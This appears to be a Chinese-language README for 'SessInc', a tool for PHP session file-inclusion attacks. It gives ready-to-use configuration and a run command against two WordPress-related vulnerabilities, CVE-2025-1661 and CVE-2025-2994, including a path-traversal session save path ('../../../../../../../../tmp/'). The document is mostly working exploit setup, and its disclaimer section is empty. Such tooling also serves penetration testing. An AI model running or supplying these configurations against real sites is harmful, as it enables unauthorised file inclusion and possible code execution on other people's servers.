# SessInc

一个用于进行 php session 文件包含攻击的渗透测试工具

# 使用说明

## CVE-2025-1661

配置文件

```toml
[vuln]
arg = "template"
field = "params"

[request.params]
value = "a"
min_symbols = "1"
action = "woof_text_search"
```

执行

```sh
sessinc -u https://target/wp-admin/admin-ajax.php
```

## CVE-2025-2994

配置文件

```toml
[vuln]
arg = "__kubio-site-edit-iframe-classic-template"
field = "params"

[request.params]
__kubio-site-edit-iframe-preview = "true"

[request.headers]
Referer = "https://target/"

[session]
save_path = "../../../../../../../../tmp/"
```

# 免责声明
